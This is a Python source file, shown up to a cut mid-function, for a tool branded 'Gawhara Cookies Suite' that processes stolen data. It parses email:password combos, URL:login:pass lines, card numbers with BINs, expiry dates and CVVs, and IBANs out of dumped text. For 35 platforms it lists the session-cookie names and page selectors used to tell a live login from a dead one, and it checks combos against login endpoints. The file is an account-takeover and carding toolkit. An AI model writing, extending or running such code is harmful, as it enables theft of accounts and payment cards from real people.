import os
import re
import sys
import csv
import time
import json
import queue
import shutil
import zipfile
import hashlib
import threading
import unicodedata
import webbrowser
from urllib.parse import urlparse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

try:
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.common.by import By
    SELENIUM_AVAILABLE = True
except ImportError:
    SELENIUM_AVAILABLE = False

os.system("")

CYAN = "\033[96m"
GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
MAGENTA = "\033[95m"
WHITE = "\033[97m"
GRAY = "\033[90m"
BOLD = "\033[1m"
RESET = "\033[0m"

PRINT_LOCK = threading.Lock()
SEEN_TOKENS_LOCK = threading.Lock()
CACHE_LOCK = threading.Lock()
RECORDS_LOCK = threading.Lock()
SEEN_TOKEN_HASHES = set()

BASE_SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
CACHE_FILE = os.path.join(BASE_SCRIPT_DIR, ".gawhara_cache_v11.json")
HISTORY_FILE = os.path.join(BASE_SCRIPT_DIR, ".gawhara_account_history_v11.json")
CACHE_TTL_SECONDS = 6 * 3600  # 6 hours

BANNER = f"""{CYAN}{BOLD}
 ██████╗  █████╗ ██╗    ██╗██╗  ██╗ █████╗ ██████╗  █████╗ 
██╔════╝ ██╔══██╗██║    ██║██║  ██║██╔══██╗██╔══██╗██╔══██╗
██║  ███╗███████║██║ █╗ ██║███████║███████║██████╔╝███████║
██║   ██║██╔══██║██║███╗██║██╔══██║██╔══██║██╔══██╗██╔══██║
╚██████╔╝██║  ██║╚███╔███╔╝██║  ██║██║  ██║██║  ██║██║  ██║
 ╚═════╝ ╚═╝  ╚═╝ ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝
 ██████╗ ██████╗  ██████╗ ██╗  ██╗██╗███████╗███████╗
██╔════╝██╔═══██╗██╔═══██╗██║ ██╔╝██║██╔════╝██╔════╝
██║     ██║   ██║██║   ██║█████╔╝ ██║█████╗  ███████╗
██║     ██║   ██║██║   ██║██╔═██╗ ██║██╔══╝  ╚════██║
╚██████╗╚██████╔╝╚██████╔╝██║  ██╗██║███████╗███████║
 ╚═════╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚═╝╚══════╝╚══════╝
{MAGENTA}  ========================================================================================
   Gawhara Cookies Suite v11.15 | Combos + ULP + Keys + BINs + M3U + Drop Links + Double-Check
  ========================================================================================{RESET}
"""

IGNORED_EXTENSIONS = {
    ".exe", ".dll", ".rar", ".7z", ".png", ".jpg", ".jpeg",
    ".gif", ".mp4", ".mp3", ".pdf", ".sqlite", ".db", ".ldb", ".dat",
    ".bin", ".ico", ".svg", ".woff", ".ttf", ".html", ".htm", ".py", ".bat"
}

INVALID_COOKIE_NAMES_RE = re.compile(r"[\s\t\r\n;\"'\\{}()\[\],/]")
INVALID_COOKIE_VALUES = {"", "=", "null", "undefined", "none", "deleted", "expired"}

BIN_LINE_RE = re.compile(
    r"(?im)\b(?:bin|bins|card[_\s-]?bin|iin)\b[\s:=\-#]*([0-9xX*]{6,16})"
)
FECHA_LINE_RE = re.compile(
    r"(?im)\b(?:fecha|exp|expiry|expiration|vencimiento)\b[\s:=\-#]*(\d{1,2}\s*[|/\\-]\s*\d{2,4})"
)
CVV_LINE_RE = re.compile(
    r"(?im)\b(?:cvv|cvc|ccv)\b[\s:=\-#]*([^\r\n]+)"
)
IP_LINE_RE = re.compile(
    r"(?im)\b(?:ip|pais|pa[ií]s|country|region|zona)\b[\s:=\-#]*([^\r\n]+)"
)
CARD_NUMBER_RE = re.compile(
    r"\b([3456][0-9]{5,15})\b"
)
PIPE_CARD_RE = re.compile(
    r"(?m)^(?:[./]?(?:wh|chk|st)\s+)?([3456][0-9]{11,18})\|(\d{1,2})\|(\d{2,4})\|([0-9xX*]{2,4})[:|]?\s*$"
)

COMBO_LINE_RE = re.compile(
    r"(?im)^([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})[:|;]([^\s|]+)(.*)$"
)
URL_LOGIN_PASS_RE = re.compile(
    r"(?im)^(?:https?://[^\s:|]+(?::\d+)?/[^\s:|]*)[:|]([^\s:|@]+)[:|]([^\s\r\n]+)(.*)$"
)
MAILPASS_LINE_RE = re.compile(
    r"(?im)^[^\r\n@]+@(?:hotmail|outlook|live|msn)\.[a-z0-9.-]+[:|;][^\s\r\n]+"
)
ACTIVATION_KEY_RE = re.compile(
    r"(?m)^[A-Z0-9]{16,32}$"
)
FORMATTED_KEY_RE = re.compile(
    r"(?m)^(?:[A-Z0-9]{4,8}[-_]){2,6}[A-Z0-9]{4,8}$"
)

M3U_STREAM_RE = re.compile(r"(?im)^https?://[^\s]+\.(?:m3u8?|ts)(?:\?[^\s]*)?$")
IBAN_RE = re.compile(r"\b[A-Z]{2}\d{2}[A-Z0-9]{10,30}\b")


def extract_m3u_and_iban_records(text, source_name=""):
    if not text:
        return [], []
    m3u_links = []
    seen_m3u = set()
    for m in M3U_STREAM_RE.finditer(text):
        u = m.group(0).strip()
        if u not in seen_m3u:
            seen_m3u.add(u)
            m3u_links.append({
                "url": u,
                "type": "iptv_m3u_stream",
                "topics": "IPTV / M3U",
                "source_file": source_name,
                "fetch_status": "Stream Link Extracted"
            })

    iban_entries = []
    seen_iban = set()
    for m in IBAN_RE.finditer(text):
        ib = m.group(0).strip()
        if ib not in seen_iban:
            seen_iban.add(ib)
            iban_entries.append({
                "bin": ib[:6],
                "pattern": ib,
                "fecha": "N/A",
                "cvv": "N/A",
                "ip_region": "ES" if ib.startswith("ES") else "IBAN",
                "topics": ["Spain IBAN" if ib.startswith("ES") else "IBAN"]
            })
    return m3u_links, iban_entries

URL_EXTRACT_RE = re.compile(r"(?i)\bhttps?://[^\s<>'\"`)\]]+")

PLATFORMS = {
    "1": {
        "key": "netflix",
        "aliases": ["netflix", "nf"],
        "name": "Netflix",
        "default_domain": ".netflix.com",
        "domains": ["netflix.com"],
        "cookie_keys": ["NetflixId", "SecureNetflixId"],
        "url": "https://www.netflix.com",
        "api_url": "https://www.netflix.com",
        "bad_urls": ["/login", "/signup"],
        "good_selectors": [".profile-gate-label", ".choose-profile", "[data-uia='profile-button']"]
    },
    "2": {
        "key": "chatgpt",
        "aliases": ["chatgpt", "openai", "gpt"],
        "name": "ChatGPT",
        "default_domain": ".chatgpt.com",
        "domains": ["chatgpt.com", "openai.com"],
        "cookie_keys": ["__Secure-next-auth.session-token", "__Secure-next-auth.session-token.0"],
        "url": "https://chatgpt.com",
        "api_url": "https://chatgpt.com/api/auth/session",
        "bad_urls": ["/auth/login"],
        "bad_selectors": ["[data-testid='login-button']"],
        "good_selectors": ["[data-testid='profile-button']", "button[aria-label='Open sidebar']"]
    },
    "3": {
        "key": "claude",
        "aliases": ["claude", "anthropic"],
        "name": "Claude AI",
        "default_domain": ".claude.ai",
        "domains": ["claude.ai"],
        "cookie_keys": ["sessionKey"],
        "url": "https://claude.ai",
        "api_url": "https://claude.ai",
        "bad_urls": ["/login"],
        "bad_selectors": ["button:has-text('Continue with Google')"],
        "good_selectors": ["[data-testid='user-menu-button']", "fieldset"]
    },
    "4": {
        "key": "gemini",
        "aliases": ["gemini", "bard"],
        "name": "Gemini",
        "default_domain": ".google.com",
        "domains": ["google.com"],
        "cookie_keys": ["__Secure-1PSID", "__Secure-3PSID"],
        "url": "https://gemini.google.com",
        "api_url": "https://gemini.google.com",
        "bad_urls": ["accounts.google.com"],
        "bad_selectors": ["a[href*='accounts.google.com']"],
        "good_selectors": ["img[alt*='Google Account']", "a[aria-label*='Google Account']", "rich-textarea"]
    },
    "5": {
        "key": "google",
        "aliases": ["google", "gmail"],
        "name": "Google",
        "default_domain": ".google.com",
        "domains": ["google.com"],
        "cookie_keys": ["SID", "HSID", "SSID", "APISID", "SAPISID"],
        "url": "https://myaccount.google.com",
        "api_url": "https://myaccount.google.com",
        "bad_urls": ["accounts.google.com", "servicelogin"],
        "bad_selectors": ["a[href*='ServiceLogin']"],
        "good_selectors": ["img[alt*='Google Account']", "a[aria-label*='Google Account']"]
    },
    "6": {
        "key": "youtube",
        "aliases": ["youtube", "yt"],
        "name": "YouTube",
        "default_domain": ".youtube.com",
        "domains": ["youtube.com", "google.com"],
        "cookie_keys": ["__Secure-3PSID", "SAPISID", "SID"],
        "url": "https://www.youtube.com",
        "api_url": "https://www.youtube.com",
        "bad_urls": ["accounts.google.com"],
        "bad_selectors": ["a[aria-label='Sign in']"],
        "good_selectors": ["#avatar-btn", "button#avatar-btn"]
    },
    "7": {
        "key": "spotify",
        "aliases": ["spotify"],
        "name": "Spotify",
        "default_domain": ".spotify.com",
        "domains": ["spotify.com"],
        "cookie_keys": ["sp_dc", "sp_key"],
        "url": "https://open.spotify.com",
        "api_url": "https://open.spotify.com",
        "bad_urls": ["accounts.spotify.com", "/login"],
        "bad_selectors": ["[data-testid='login-button']"],
        "good_selectors": ["[data-testid='user-widget-link']", "button[data-testid='user-widget-link']"]
    },
    "8": {
        "key": "facebook",
        "aliases": ["facebook", "fb"],
        "name": "Facebook",
        "default_domain": ".facebook.com",
        "domains": ["facebook.com"],
        "cookie_keys": ["c_user", "xs"],
        "url": "https://www.facebook.com",
        "api_url": "https://www.facebook.com",
        "bad_urls": ["/login", "checkpoint"],
        "bad_selectors": ["input[name='email']", "button[name='login']"],
        "good_selectors": ["[aria-label='Your profile']", "[aria-label='Account']", "svg[aria-label='Your profile']"]
    },
    "9": {
        "key": "instagram",
        "aliases": ["instagram", "insta", "ig"],
        "name": "Instagram",
        "default_domain": ".instagram.com",
        "domains": ["instagram.com"],
        "cookie_keys": ["sessionid", "ds_user_id"],
        "url": "https://www.instagram.com",
        "api_url": "https://www.instagram.com",
        "bad_urls": ["/accounts/login"],
        "bad_selectors": ["input[name='username']"],
        "good_selectors": ["svg[aria-label='Home']", "a[href*='/direct/inbox/']"]
    },
    "10": {
        "key": "twitter",
        "aliases": ["twitter", "x.com"],
        "name": "Twitter / X",
        "default_domain": ".x.com",
        "domains": ["x.com", "twitter.com"],
        "cookie_keys": ["auth_token", "ct0"],
        "url": "https://x.com/home",
        "api_url": "https://x.com/home",
        "bad_urls": ["/i/flow/login", "/login"],
        "bad_selectors": ["[data-testid='loginButton']"],
        "good_selectors": ["[data-testid='SideNav_AccountSwitcher_Button']", "[data-testid='AppTabBar_Home_Link']"]
    },
    "11": {
        "key": "tiktok",
        "aliases": ["tiktok"],
        "name": "TikTok",
        "default_domain": ".tiktok.com",
        "domains": ["tiktok.com"],
        "cookie_keys": ["sessionid", "sessionid_ss", "sid_tt"],
        "url": "https://www.tiktok.com",
        "api_url": "https://www.tiktok.com",
        "bad_urls": ["/login"],
        "bad_selectors": ["#header-login-button"],
        "good_selectors": ["[data-e2e='profile-icon']", "[data-e2e='nav-profile']"]
    },
    "12": {
        "key": "twitch",
        "aliases": ["twitch"],
        "name": "Twitch",
        "default_domain": ".twitch.tv",
        "domains": ["twitch.tv"],
        "cookie_keys": ["auth-token", "twilight-user"],
        "url": "https://www.twitch.tv",
        "api_url": "https://www.twitch.tv",
        "bad_urls": ["/login"],
        "bad_selectors": ["[data-a-target='login-button']"],
        "good_selectors": ["[data-a-target='user-menu-toggle']"]
    },
    "13": {
        "key": "kick",
        "aliases": ["kick"],
        "name": "Kick",
        "default_domain": ".kick.com",
        "domains": ["kick.com"],
        "cookie_keys": ["kick_session", "XSRF-TOKEN"],
        "url": "https://kick.com/api/v1/user",
        "api_url": "https://kick.com/api/v1/user",
        "bad_urls": ["/login"],
        "bad_selectors": ["button[data-testid='login-button']"],
        "good_selectors": ["[data-testid='user-menu']", "img[alt*='avatar']"]
    },
    "14": {
        "key": "amazon",
        "aliases": ["amazon", "amzn"],
        "name": "Amazon",
        "default_domain": ".amazon.com",
        "domains": ["amazon.com", "amazon.eg", "amazon.co.uk", "amazon.de", "amazon.ae", "amazon.sa"],
        "cookie_keys": ["at-main", "sess-at-main", "x-main", "at-acbeg", "at-acbde", "at-acbuk"],
        "url": "https://www.amazon.com",
        "api_url": "https://www.amazon.com",
        "bad_urls": ["/ap/signin"],
        "bad_selectors": ["input[name='email']", "#ap_email"],
        "good_selectors": ["#nav-link-accountList", ".ya-card-cell"]
    },
    "15": {
        "key": "paypal",
        "aliases": ["paypal"],
        "name": "PayPal",
        "default_domain": ".paypal.com",
        "domains": ["paypal.com"],
        "cookie_keys": ["TLTSID", "LANG", "x-pp-s"],
        "url": "https://www.paypal.com/myaccount/summary",
        "api_url": "https://www.paypal.com/myaccount/summary",
        "bad_urls": ["/signin", "/login"],
        "bad_selectors": ["#ul-btn"],
        "good_selectors": ["#header-logout", "[data-testid='header-profile']"]
    },
    "16": {
        "key": "steam",
        "aliases": ["steam"],
        "name": "Steam",
        "default_domain": ".steampowered.com",
        "domains": ["steampowered.com", "steamcommunity.com"],
        "cookie_keys": ["steamLoginSecure", "sessionid"],
        "url": "https://store.steampowered.com",
        "api_url": "https://store.steampowered.com",
        "bad_urls": ["/login"],
        "bad_selectors": ["a.global_action_link[href*='login']"],
        "good_selectors": ["#account_pulldown", ".youraccount_page"]
    },
    "17": {
        "key": "epic",
        "aliases": ["epicgames", "epic", "epic games"],
        "name": "Epic Games",
        "default_domain": ".epicgames.com",
        "domains": ["epicgames.com"],
        "cookie_keys": ["EPIC_SESSION_AP", "EPIC_SSO", "EPIC_BEARER_TOKEN"],
        "url": "https://store.epicgames.com",
        "api_url": "https://store.epicgames.com",
        "bad_urls": ["/id/login"],
        "bad_selectors": ["#sign-in"],
        "good_selectors": ["#user-account-display-name", "[data-testid='account-settings']"]
    },
    "18": {
        "key": "minecraft",
        "aliases": ["minecraft", "mc"],
        "name": "Minecraft",
        "default_domain": ".minecraft.net",
        "domains": ["minecraft.net", "xboxlive.com", "live.com"],
        "cookie_keys": ["__Host-MSAAUTH", "MSPOK", "msa"],
        "url": "https://www.minecraft.net",
        "api_url": "https://www.minecraft.net",
        "bad_urls": ["/login", "login.live.com"],
        "bad_selectors": ["a[data-testid='sign-in-button']"],
        "good_selectors": ["[data-testid='profile-menu']", ".profile-card"]
    },
    "19": {
        "key": "roblox",
        "aliases": ["roblox"],
        "name": "Roblox",
        "default_domain": ".roblox.com",
        "domains": ["roblox.com"],
        "cookie_keys": [".ROBLOSECURITY"],
        "url": "https://users.roblox.com/v1/users/authenticated",
        "api_url": "https://users.roblox.com/v1/users/authenticated",
        "bad_urls": ["/login", "/newlogin"],
        "bad_selectors": ["#header-login-button"],
        "good_selectors": ["#nav-profile", ".age-bracket-label"]
    },
    "20": {
        "key": "ebay",
        "aliases": ["ebay"],
        "name": "eBay",
        "default_domain": ".ebay.com",
        "domains": ["ebay.com", "ebay.co.uk", "ebay.de"],
        "cookie_keys": ["ebay", "dp1", "nonsession", "s"],
        "url": "https://www.ebay.com/mys/home",
        "api_url": "https://www.ebay.com/mys/home",
        "bad_urls": ["signin.ebay.com", "/signin"],
        "bad_selectors": ["#userid", "#signin-form"],
        "good_selectors": ["#gh-ug", ".gh-identity"]
    },
    "21": {
        "key": "crypto",
        "aliases": ["crypto", "cryypto", "crypto.com", "coinbase", "wallet"],
        "name": "Crypto",
        "default_domain": ".crypto.com",
        "domains": ["crypto.com", "coinbase.com", "kraken.com"],
        "cookie_keys": ["session", "auth_token", "__cf_bm"],
        "url": "https://crypto.com",
        "api_url": "https://crypto.com",
        "bad_urls": ["/login", "/signin"],
        "bad_selectors": ["input[type='password']"],
        "good_selectors": ["[data-testid='user-menu']", ".account-menu"]
    },
    "22": {
        "key": "shopping",
        "aliases": ["shopping", "shop", "cart", "checkout"],
        "name": "Shopping",
        "default_domain": ".shop.app",
        "domains": ["shop.app", "shopping.google.com"],
        "cookie_keys": ["cart", "_secure_session_id", "session_id"],
        "url": "https://shop.app",
        "api_url": "https://shop.app",
        "bad_urls": ["/login", "/signin"],
        "bad_selectors": ["input[name='email']"],
        "good_selectors": ["[data-testid='profile']", ".account-icon"]
    },
    "23": {
        "key": "aliexpress",
        "aliases": ["aliexpress", "alibaba", "alibabaalexpripers", "ali"],
        "name": "AliExpress / Alibaba",
        "default_domain": ".aliexpress.com",
        "domains": ["aliexpress.com", "alibaba.com"],
        "cookie_keys": ["xman_us_f", "acs_us_a_t", "xman_t", "_m_h5_tk"],
        "url": "https://www.aliexpress.com",
        "api_url": "https://www.aliexpress.com",
        "bad_urls": ["login.aliexpress.com", "/login"],
        "bad_selectors": ["#fm-login-id"],
        "good_selectors": [".my-account", "[data-spm='account']"]
    },
    "24": {
        "key": "apple",
        "aliases": ["apple", "icloud", "appleid"],
        "name": "Apple",
        "default_domain": ".apple.com",
        "domains": ["apple.com", "icloud.com"],
        "cookie_keys": ["dslang", "site", "X-APPLE-WEBAUTH-TOKEN", "acack"],
        "url": "https://account.apple.com",
        "api_url": "https://account.apple.com",
        "bad_urls": ["/sign-in", "idmsa.apple.com"],
        "bad_selectors": ["#account_name_text_field"],
        "good_selectors": [".account-name", ".signed-in"]
    },
    "25": {
        "key": "xbox",
        "aliases": ["xbox", "xboxlive"],
        "name": "Xbox",
        "default_domain": ".xbox.com",
        "domains": ["xbox.com", "xboxlive.com", "live.com"],
        "cookie_keys": ["__Host-MSAAUTH", "MSPOK", "XBXX"],
        "url": "https://www.xbox.com",
        "api_url": "https://www.xbox.com",
        "bad_urls": ["login.live.com", "/login"],
        "bad_selectors": ["#i0116"],
        "good_selectors": [".profile-gamertag", "[data-testid='gamertag']"]
    },
    "26": {
        "key": "rockstar",
        "aliases": ["rockstar", "socialclub", "gta"],
        "name": "Rockstar",
        "default_domain": ".rockstargames.com",
        "domains": ["rockstargames.com", "socialclub.rockstargames.com"],
        "cookie_keys": ["BearerToken", "sc_auth_token", "session"],
        "url": "https://socialclub.rockstargames.com",
        "api_url": "https://socialclub.rockstargames.com",
        "bad_urls": ["/login", "signin.rockstargames.com"],
        "bad_selectors": ["input[name='email']"],
        "good_selectors": [".sc-profile", ".user-avatar"]
    },
    "27": {
        "key": "temu",
        "aliases": ["temu"],
        "name": "Temu",
        "default_domain": ".temu.com",
        "domains": ["temu.com"],
        "cookie_keys": ["verify-code", "AccessToken", "user_id"],
        "url": "https://www.temu.com",
        "api_url": "https://www.temu.com",
        "bad_urls": ["/login"],
        "bad_selectors": ["input[placeholder*='email']"],
        "good_selectors": [".user-info", "[data-testid='user-info']"]
    },
    "28": {
        "key": "shopify",
        "aliases": ["shopify"],
        "name": "Shopify",
        "default_domain": ".shopify.com",
        "domains": ["shopify.com", "myshopify.com"],
        "cookie_keys": ["_secure_session_id", "secure_customer_sig", "keep_alive"],
        "url": "https://accounts.shopify.com",
        "api_url": "https://accounts.shopify.com",
        "bad_urls": ["/login", "/signin"],
        "bad_selectors": ["input[type='email']"],
        "good_selectors": [".user-name", "[data-testid='account-switcher']"]
    },
    "29": {
        "key": "binance",
        "aliases": ["binance", "bnb"],
        "name": "Binance",
        "default_domain": ".binance.com",
        "domains": ["binance.com"],
        "cookie_keys": ["p20t", "bnc-uuid", "csrftoken", "logined"],
        "url": "https://www.binance.com",
        "api_url": "https://www.binance.com",
        "bad_urls": ["/login"],
        "bad_selectors": ["input[name='username']"],
        "good_selectors": [".header-user-info", "[data-testid='header-user']"]
    },
    "30": {
        "key": "hotmail",
        "aliases": ["hotmail", "outlook", "live.com", "mailpass"],
        "name": "Hotmail",
        "default_domain": ".live.com",
        "domains": ["live.com", "outlook.live.com", "hotmail.com"],
        "cookie_keys": ["MSPOK", "__Host-MSAAUTH", "uaid", "WLSSC"],
        "url": "https://outlook.live.com/mail/0/",
        "api_url": "https://outlook.live.com/mail/0/",
        "bad_urls": ["login.live.com", "/login"],
        "bad_selectors": ["#i0116", "#i0118"],
        "good_selectors": ["[data-testid='meInitialsAvatar']", "#meInitialsButton"]
    },
    "31": {
        "key": "fortnite",
        "aliases": ["fortnite", "fn"],
        "name": "Fortnite",
        "default_domain": ".fortnite.com",
        "domains": ["fortnite.com", "epicgames.com"],
        "cookie_keys": ["EPIC_SESSION_AP", "EPIC_SSO", "EPIC_BEARER_TOKEN"],
        "url": "https://www.fortnite.com",
        "api_url": "https://www.fortnite.com",
        "bad_urls": ["/id/login", "/login"],
        "bad_selectors": ["#sign-in"],
        "good_selectors": ["#user-account-display-name", "[data-testid='account-settings']"]
    },
    "32": {
        "key": "valorant",
        "aliases": ["valorant", "val", "riot"],
        "name": "Valorant",
        "default_domain": ".playvalorant.com",
        "domains": ["playvalorant.com", "riotgames.com"],
        "cookie_keys": ["tdid", "clid", "ssid", "sub"],
        "url": "https://playvalorant.com",
        "api_url": "https://playvalorant.com",
        "bad_urls": ["auth.riotgames.com", "/login"],
        "bad_selectors": ["input[name='username']"],
        "good_selectors": [".riotbar-account-name", "[data-testid='riotbar-account']"]
    },
    "33": {
        "key": "canva",
        "aliases": ["canva"],
        "name": "Canva",
        "default_domain": ".canva.com",
        "domains": ["canva.com"],
        "cookie_keys": ["canva_session", "canva_auth", "_csrf"],
        "url": "https://www.canva.com",
        "api_url": "https://www.canva.com",
        "bad_urls": ["/login", "/signup"],
        "bad_selectors": ["input[name='email']"],
        "good_selectors": ["[data-testid='user-menu']", ".profile-avatar"]
    },
    "34": {
        "key": "disneyplus",
        "aliases": ["disneyplus", "disney+", "disney plus", "disney"],
        "name": "Disney+",
        "default_domain": ".disneyplus.com",
        "domains": ["disneyplus.com"],
        "cookie_keys": ["bamtech_session", "disney_session", "access_token"],
        "url": "https://www.disneyplus.com/home",
        "api_url": "https://www.disneyplus.com/home",
        "bad_urls": ["/login", "/identity/login"],
        "bad_selectors": ["input[type='email']"],
        "good_selectors": ["[data-testid='profile-icon']", ".profile-switcher"]
    },
    "35": {
        "key": "telegram",
        "aliases": ["telegram", "tg", "t.me"],
        "name": "Telegram",
        "default_domain": ".telegram.org",
        "domains": ["telegram.org", "web.telegram.org", "t.me"],
        "cookie_keys": ["stel_token", "stel_ssid", "user_auth", "dc"],
        "url": "https://web.telegram.org/k/",
        "api_url": "https://web.telegram.org/k/",
        "bad_urls": ["/login", "oauth.telegram.org"],
        "bad_selectors": [".login-form", "input[type='tel']"],
        "good_selectors": [".chat-list", ".sidebar-header"]
    }
}

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Accept-Language": "en-US,en;q=0.9"
}


def resolve_export_base_dir(input_folder, custom_export_raw):
    cleaned = (custom_export_raw or "").strip().strip('"')
    if cleaned:
        abs_cleaned = os.path.abspath(cleaned)
        try:
            common = os.path.commonpath([os.path.abspath(input_folder), abs_cleaned])
            if common == os.path.abspath(input_folder):
                return os.path.join(os.path.dirname(os.path.abspath(input_folder)), "Gawhara_Exports_Out")
        except ValueError:
            pass
        return abs_cleaned

    desktop_dir = os.path.join(os.path.expanduser("~"), "Desktop")
    parent_target = desktop_dir if os.path.isdir(desktop_dir) else os.path.dirname(os.path.abspath(input_folder))
    return os.path.join(parent_target, "Gawhara_Exports")


def normalize_unicode_text(text):
    if not text:
        return ""
    norm = unicodedata.normalize("NFKC", str(text))
    return "".join(ch for ch in norm if not unicodedata.combining(ch))


def is_sane_cookie_pair(name, val):
    if not name or not val:
        return False
    if len(name) > 120 or INVALID_COOKIE_NAMES_RE.search(name):
        return False
    if val.strip().lower() in INVALID_COOKIE_VALUES:
        return False
    return True


def classify_url_type(url):
    low = url.lower()
    if "t.me/" in low or "telegram.me/" in low:
        return "telegram_channel"
    if any(host in low for host in ["gofile.io", "anonfiles", "sendspace.com", "mega.nz", "mediafire.com", "drive.google.com", "pixeldrain.com", "workupload.com", "krakenfiles.com", "send.cm"]) or low.endswith((".zip", ".rar", ".7z", ".txt", ".json")):
        return "download_drop"
    return "external_link"


def extract_external_links(text, source_name=""):
    if not text:
        return []
    found = []
    seen = set()
    topics = detect_topic_tag(normalize_unicode_text(f"{source_name}\n{text}"))
    for m in URL_EXTRACT_RE.finditer(text):
        url = m.group(0).rstrip(".,;:!?")
        if url in seen:
            continue
        seen.add(url)
        found.append({
            "url": url,
            "type": classify_url_type(url),
            "topics": ", ".join(topics),
            "source_file": source_name,
            "fetch_status": "Pending" if classify_url_type(url) == "download_drop" else "Channel / Info Link"
        })
    return found


def detect_combo_service(email, extra_meta="", source_name=""):
    combined = normalize_unicode_text(f"{source_name} {extra_meta} {email}").lower()
    service_rules = [
        ("nordvpn", "NordVPN"),
        ("expressvpn", "ExpressVPN"),
        ("stan", "Stan"),
        ("netflix", "Netflix"),
        ("spotify", "Spotify"),
        ("disney", "Disney+"),
        ("crunchyroll", "Crunchyroll"),
        ("deezer", "Deezer"),
        ("paramount", "Paramount+"),
        ("dazn", "DAZN"),
        ("shahid", "Shahid VIP"),
        ("mbc", "Shahid VIP"),
        ("duolingo", "Duolingo"),
        ("torbox", "TorBox"),
        ("capcut", "CapCut"),
        ("brazzers", "Brazzers"),
        ("faphouse", "Faphouse"),
        ("fantasyhd", "FantasyHD"),
        ("hbo", "HBO"),
        ("onlyfans", "OnlyFans"),
        ("mycanal", "MyCanal"),
        ("chatgpt", "ChatGPT"),
        ("openai", "ChatGPT"),
        ("claude", "Claude AI"),
        ("canva", "Canva"),
        ("steam", "Steam"),
        ("epic", "Epic Games"),
        ("fortnite", "Fortnite"),
        ("valorant", "Valorant"),
        ("riot", "Valorant"),
        ("roblox", "Roblox"),
        ("minecraft", "Minecraft"),
        ("xbox", "Xbox"),
        ("psn", "PlayStation"),
        ("uplay", "Ubisoft / uPlay"),
        ("rockstar", "Rockstar"),
        ("amazon", "Amazon"),
        ("paypal", "PayPal"),
        ("ebay", "eBay"),
        ("aliexpress", "AliExpress"),
        ("temu", "Temu"),
        ("shopify", "Shopify"),
        ("binance", "Binance"),
        ("crypto", "Crypto"),
        ("apple", "Apple"),
        ("icloud", "Apple"),
        ("facebook", "Facebook"),
        ("instagram", "Instagram"),
        ("tiktok", "TikTok"),
        ("twitch", "Twitch"),
        ("kick", "Kick"),
        ("discord", "Discord"),
        ("reddit", "Reddit"),
        ("telegram", "Telegram"),
    ]
    for kw, label in service_rules:
        if kw in combined:
            return label

    domain = email.split("@", 1)[-1].lower()
    if any(d in domain for d in ["gmail.com", "googlemail.com"]):
        return "Gmail"
    if any(d in domain for d in ["hotmail.", "outlook.", "live.", "msn."]):
        return "Microsoft / Hotmail"
    if "yahoo." in domain:
        return "Yahoo"
    return "General"


def check_combo_live_endpoint(email, password, service):
    """Performs an initial Live Combo Endpoint Check against the target platform's login/auth endpoint."""
    session = requests.Session()
    session.headers.update(HEADERS)

    service_endpoints = {
        "NordVPN": ("https://my.nordaccount.com/oauth2/login", ["nordaccount.com", "nordvpn.com"]),
        "Stan": ("https://www.stan.com.au/login", ["stan.com.au"]),
        "Netflix": ("https://www.netflix.com/login", ["netflix.com"]),
        "Spotify": ("https://accounts.spotify.com/en/login", ["spotify.com"]),
        "Disney+": ("https://www.disneyplus.com/identity/login", ["disneyplus.com"]),
        "Crunchyroll": ("https://sso.crunchyroll.com/login", ["crunchyroll.com"]),
        "Deezer": ("https://www.deezer.com/en/login", ["deezer.com"]),
        "Paramount+": ("https://www.paramountplus.com/account/signin/", ["paramountplus.com"]),
        "DAZN": ("https://myaccount.dazn.com/login", ["dazn.com"]),
        "Duolingo": ("https://www.duolingo.com/", ["duolingo.com"]),
        "Canva": ("https://www.canva.com/login", ["canva.com"]),
        "Steam": ("https://steamcommunity.com/login/home/", ["steamcommunity.com", "steampowered.com"]),
        "Epic Games": ("https://www.epicgames.com/id/login", ["epicgames.com"]),
        "Roblox": ("https://www.roblox.com/login", ["roblox.com"]),
        "Amazon": ("https://www.amazon.com/ap/signin", ["amazon.com"]),
        "PayPal": ("https://www.paypal.com/signin", ["paypal.com"]),
        "Gmail": ("https://accounts.google.com/ServiceLogin", ["accounts.google.com"]),
        "Microsoft / Hotmail": ("https://login.live.com/", ["login.live.com", "microsoftonline.com"]),
        "Yahoo": ("https://login.yahoo.com/", ["login.yahoo.com"]),
    }

    target_url, expected_hosts = service_endpoints.get(service, (None, []))
    if not target_url:
        domain = email.split("@", 1)[-1].strip().lower()
        target_url = f"https://{domain}"
        expected_hosts = [domain]

    try:
        resp = session.get(target_url, timeout=6, allow_redirects=True)
        final_url_low = resp.url.lower()
        if resp.status_code in (200, 301, 302, 401, 403) and any(h in final_url_low for h in expected_hosts):
            return "LIVE_ENDPOINT", f"{service} Endpoint Reachable (HTTP {resp.status_code})"
        return "UNVERIFIED", f"{service} Unexpected Response (HTTP {resp.status_code})"
    except Exception as exc:
        return "ERROR", f"{service} Endpoint Error: {str(exc)[:45]}"


def extract_combos_with_meta(text, source_name="", enable_endpoint_check=False):
    """Extracts email:password and URL:login:pass combos, detects service, and optionally runs Live Combo Endpoint Check."""
    if not text:
        return []
    items = []
    seen = set()
    for line in str(text).splitlines():
        s = line.strip()
        if not s or s.startswith("#EXTM3U") or s.startswith("#EXTINF"):
            continue
        if "@" in s:
            m = COMBO_LINE_RE.match(s)
            if m:
                email = m.group(1).strip().lower()
                pwd = m.group(2).strip()
                extra = m.group(3).strip(" |")
                key = f"{email}:{pwd}"
                if key not in seen:
                    seen.add(key)
                    service = detect_combo_service(email, extra, source_name)
                    if enable_endpoint_check:
                        ep_status, ep_detail = check_combo_live_endpoint(email, pwd, service)
                    else:
                        ep_status, ep_detail = "UNVERIFIED", "Live endpoint check disabled"
                    items.append({
                        "email": email,
                        "password": pwd,
                        "raw": key,
                        "service": service,
                        "endpoint_status": ep_status,
                        "endpoint_detail": ep_detail,
                        "meta": extra if extra else "No extra tags",
                        "source_file": source_name
                    })
        elif s.lower().startswith(("http://", "https://")):
